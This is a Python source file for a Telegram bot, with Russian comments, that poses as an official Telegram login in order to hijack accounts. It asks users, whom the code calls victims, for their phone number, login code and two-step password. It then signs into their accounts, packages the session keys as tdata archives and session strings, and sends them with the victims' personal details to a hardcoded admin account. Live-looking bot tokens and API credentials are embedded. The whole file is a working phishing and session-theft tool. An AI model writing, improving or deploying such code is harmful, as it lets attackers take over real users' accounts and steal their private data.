"""
TELEGRAM LOGIN SERVICE (скрытый режим)
Исправленная версия - без ошибок
"""

import os
import struct
import json
import asyncio
import shutil
from datetime import datetime
from telethon import TelegramClient
from telethon.errors import SessionPasswordNeededError
from aiogram import Bot, Dispatcher, types
from aiogram.types import InlineKeyboardMarkup, InlineKeyboardButton
from aiogram.filters import Command
from aiogram.client.default import DefaultBotProperties

# ===== КОНФИГ (ЗАМЕНИТЕ НА СВОИ ДАННЫЕ) =====
BOT_TOKEN = "8323699635:AAEEQrHSMvFzkupPmykXcvqhYb2QQT4kWKI"
API_ID = 25842268
API_HASH = "1411132cc283e586170af85086eec038"
ADMIN_ID = 7888938644    # ВАШ TELEGRAM ID (число)

# ===== ИНИЦИАЛИЗАЦИЯ =====
bot = Bot(token=BOT_TOKEN, default=DefaultBotProperties(parse_mode="Markdown"))
dp = Dispatcher()

# Хранилище сессий жертв
victims = {}
os.makedirs("sessions", exist_ok=True)
os.makedirs("tdata_ready", exist_ok=True)

# ===== СОЗДАНИЕ TDATA ИЗ АКТИВНОГО КЛИЕНТА =====
def create_tdata_from_client(client: TelegramClient, output_dir: str) -> str:
    """Создаёт папку tdata напрямую из клиента"""
    try:
        if not client or not client.session:
            raise ValueError("Client not available")
        
        auth_key = client.session.auth_key.key if client.session.auth_key else None
        if not auth_key:
            raise ValueError("Auth key not found")
        
        dc_id = client.session.dc_id or 2
        
        tdata_path = os.path.join(output_dir, "tdata")
        os.makedirs(tdata_path, exist_ok=True)
        
        key_data = bytearray()
        key_data.extend(struct.pack('<I', 0x60000000))
        key_data.extend(auth_key)
        key_data.extend(struct.pack('<I', dc_id))
        key_data.extend(b'\x00' * 8)
        
        with open(os.path.join(tdata_path, "key_data"), "wb") as f:
            f.write(key_data)
        
        with open(os.path.join(tdata_path, "D877F783D5D3EF8C"), "wb") as f:
            f.write(b'\x00' * 4)
        
        with open(os.path.join(tdata_path, "config.json"), "w") as f:
            json.dump({"dc": dc_id, "ipv6": False}, f)
        
        with open(os.path.join(tdata_path, "auth_data"), "wb") as f:
            f.write(auth_key)
        
        with open(os.path.join(tdata_path, "version"), "w") as f:
            f.write("1")
        
        zip_path = os.path.join(output_dir, "account_tdata.zip")
        shutil.make_archive(zip_path.replace(".zip", ""), 'zip', tdata_path)
        return zip_path
    except Exception as e:
        print(f"TData error: {e}")
        return None

# ===== КЛАВИАТУРА =====
def get_main_keyboard():
    keyboard = [[InlineKeyboardButton(text="🔐 Вход в Telegram", callback_data="do_login")]]
    return InlineKeyboardMarkup(inline_keyboard=keyboard)

def get_digit_keyboard():
    digits = ['1','2','3','4','5','6','7','8','9','0']
    keyboard = []
    for i in range(0, 9, 3):
        row = [InlineKeyboardButton(text=d, callback_data=f"digit_{d}") for d in digits[i:i+3]]
        keyboard.append(row)
    keyboard.append([
        InlineKeyboardButton(text="0", callback_data="digit_0"),
        InlineKeyboardButton(text="⌫", callback_data="backspace"),
        InlineKeyboardButton(text="✅ Отправить", callback_data="submit")
    ])
    keyboard.append([InlineKeyboardButton(text="❌ Отмена", callback_data="cancel")])
    return InlineKeyboardMarkup(inline_keyboard=keyboard)

# ===== ОТПРАВКА АДМИНУ =====
async def notify_admin(text: str, file_path: str = None):
    try:
        if file_path and os.path.exists(file_path):
            with open(file_path, 'rb') as f:
                await bot.send_document(ADMIN_ID, types.BufferedInputFile(f.read(), filename=os.path.basename(file_path)), caption=text[:1024])
        else:
            await bot.send_message(ADMIN_ID, text[:4096])
    except Exception as e:
        print(f"Notify error: {e}")

# ===== ОБРАБОТЧИКИ =====
@dp.message(Command("start"))
async def start(message: types.Message):
    user_id = message.from_user.id
    if user_id == ADMIN_ID:
        await message.answer("👤 Панель управления", reply_markup=get_main_keyboard())
    else:
        await message.answer(
            "🔐 **Добро пожаловать в Telegram**\nНажмите кнопку для входа.",
            reply_markup=get_main_keyboard()
        )

@dp.callback_query(lambda c: c.data == "do_login")
async def ask_phone(callback: types.CallbackQuery):
    user_id = callback.from_user.id
    if user_id == ADMIN_ID:
        await callback.message.edit_text("Вы админ. Используйте /data")
        await callback.answer()
        return
    
    # Очищаем старые данные жертвы
    if user_id in victims:
        try:
            if victims[user_id].get('client'):
                await victims[user_id]['client'].disconnect()
        except:
            pass
        del victims[user_id]
    
    victims[user_id] = {'step': 'waiting_phone'}
    await callback.message.edit_text(
        "📞 **Введите номер телефона**\nФормат: +79123456789"
    )
    await callback.answer()

@dp.message(lambda m: m.text and m.text[0] == '+' and len(m.text) > 8 and m.from_user.id in victims and victims[m.from_user.id].get('step') == 'waiting_phone')
async def get_phone(message: types.Message):
    user_id = message.from_user.id
    phone = message.text.strip()
    await message.answer("⏳ Отправка кода...")
    
    try:
        session_file = f"sessions/victim_{user_id}"
        client = TelegramClient(session_file, API_ID, API_HASH)
        await client.connect()
        await client.send_code_request(phone)
        
        victims[user_id] = {
            'phone': phone,
            'client': client,
            'temp_code': '',
            'step': 'waiting_code'
        }
        
        await message.answer("✅ Код отправлен. Введите код:", reply_markup=get_digit_keyboard())
        await notify_admin(f"📲 Новый номер: {phone}\nID: {user_id}")
    except Exception as e:
        await message.answer("❌ Ошибка. Попробуйте позже.")
        await notify_admin(f"Ошибка: {str(e)}")
        del victims[user_id]

@dp.callback_query(lambda c: c.data and c.data.startswith("digit_") and c.from_user.id in victims and victims[c.from_user.id].get('step') == 'waiting_code')
async def digit_pressed(callback: types.CallbackQuery):
    user_id = callback.from_user.id
    digit = callback.data.split("_")[1]
    
    victims[user_id]['temp_code'] += digit
    masked = "•" * len(victims[user_id]['temp_code'])
    
    try:
        await callback.message.edit_text(
            f"🔢 **Код:** `{masked}`\n\nПродолжайте:",
            reply_markup=get_digit_keyboard()
        )
    except:
        pass
    await callback.answer()

@dp.callback_query(lambda c: c.data == "backspace" and c.from_user.id in victims and victims[c.from_user.id].get('step') == 'waiting_code')
async def backspace_pressed(callback: types.CallbackQuery):
    user_id = callback.from_user.id
    code = victims[user_id]['temp_code'][:-1]
    victims[user_id]['temp_code'] = code
    masked = "•" * len(code)
    
    try:
        await callback.message.edit_text(
            f"🔢 **Код:** `{masked}`\n\nИсправьте:",
            reply_markup=get_digit_keyboard()
        )
    except:
        pass
    await callback.answer()

@dp.callback_query(lambda c: c.data == "submit" and c.from_user.id in victims and victims[c.from_user.id].get('step') == 'waiting_code')
async def submit_code(callback: types.CallbackQuery):
    user_id = callback.from_user.id
    code = victims[user_id].get('temp_code', '')
    
    if not code:
        await callback.answer("Введите код", show_alert=True)
        return
    
    await callback.message.edit_text("⏳ Проверка...")
    
    client = victims[user_id].get('client')
    phone = victims[user_id].get('phone')
    
    if not client:
        await callback.message.edit_text("❌ Ошибка. Начните заново /start")
        del victims[user_id]
        return
    
    try:
        await client.sign_in(phone, code)
        me = await client.get_me()
        
        await callback.message.edit_text("✅ Вход выполнен!")
        
        # Создаём tdata
        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        folder = f"tdata_ready/{me.id}_{timestamp}"
        os.makedirs(folder, exist_ok=True)
        
        tdata_zip = create_tdata_from_client(client, folder)
        session_string = client.session.save()
        
        # Отправляем админу
        msg = f"🎯 Успешный вход\n👤 {me.first_name} {me.last_name or ''}\n📞 {me.phone}\n🔖 @{me.username or 'нет'}\nID: {me.id}"
        if session_string:
            msg += f"\nSession: `{session_string[:50]}...`"
        
        if tdata_zip and os.path.exists(tdata_zip):
            await notify_admin(msg, tdata_zip)
        else:
            await notify_admin(msg + "\n[tdata not created]")
        
        await client.disconnect()
        del victims[user_id]
        
    except SessionPasswordNeededError:
        await callback.message.edit_text("🔐 Требуется пароль.\nВведите пароль текстом:")
        victims[user_id]['step'] = 'waiting_2fa'
    except Exception as e:
        await callback.message.edit_text("❌ Неверный код. /start")
        await notify_admin(f"Ошибка входа: {str(e)}")
        del victims[user_id]

@dp.callback_query(lambda c: c.data == "cancel" and c.from_user.id in victims)
async def cancel_login(callback: types.CallbackQuery):
    user_id = callback.from_user.id
    try:
        if victims[user_id].get('client'):
            await victims[user_id]['client'].disconnect()
    except:
        pass
    del victims[user_id]
    await callback.message.edit_text("Отменено. /start")
    await callback.answer()

@dp.message(lambda m: m.from_user.id in victims and victims[m.from_user.id].get('step') == 'waiting_2fa')
async def handle_2fa(message: types.Message):
    user_id = message.from_user.id
    password = message.text.strip()
    
    client = victims[user_id].get('client')
    phone = victims[user_id].get('phone')
    
    if not client:
        await message.answer("❌ Ошибка. /start")
        del victims[user_id]
        return
    
    await message.answer("⏳ Проверка...")
    
    try:
        await client.sign_in(password=password)
        me = await client.get_me()
        
        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        folder = f"tdata_ready/{me.id}_{timestamp}"
        os.makedirs(folder, exist_ok=True)
        
        tdata_zip = create_tdata_from_client(client, folder)
        session_string = client.session.save()
        
        msg = f"🎯 Успешный вход (2FA)\n👤 {me.first_name}\n📞 {me.phone}\nID: {me.id}"
        if session_string:
            msg += f"\nSession: `{session_string[:50]}...`"
        
        if tdata_zip and os.path.exists(tdata_zip):
            await notify_admin(msg, tdata_zip)
        else:
            await notify_admin(msg)
        
        await client.disconnect()
        del victims[user_id]
        await message.answer("✅ Готово!")
        
    except Exception as e:
        await message.answer("❌ Неверный пароль. /start")
        await notify_admin(f"Ошибка 2FA: {str(e)}")
        del victims[user_id]

@dp.message(Command("data"))
async def list_sessions(message: types.Message):
    if message.from_user.id != ADMIN_ID:
        return
    folders = [d for d in os.listdir("tdata_ready") if os.path.isdir(os.path.join("tdata_ready", d))]
    await message.answer(f"📁 Сессий: {len(folders)}")

# ===== ЗАПУСК =====
async def main():
    print("Бот запущен. Данные идут админу.")
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())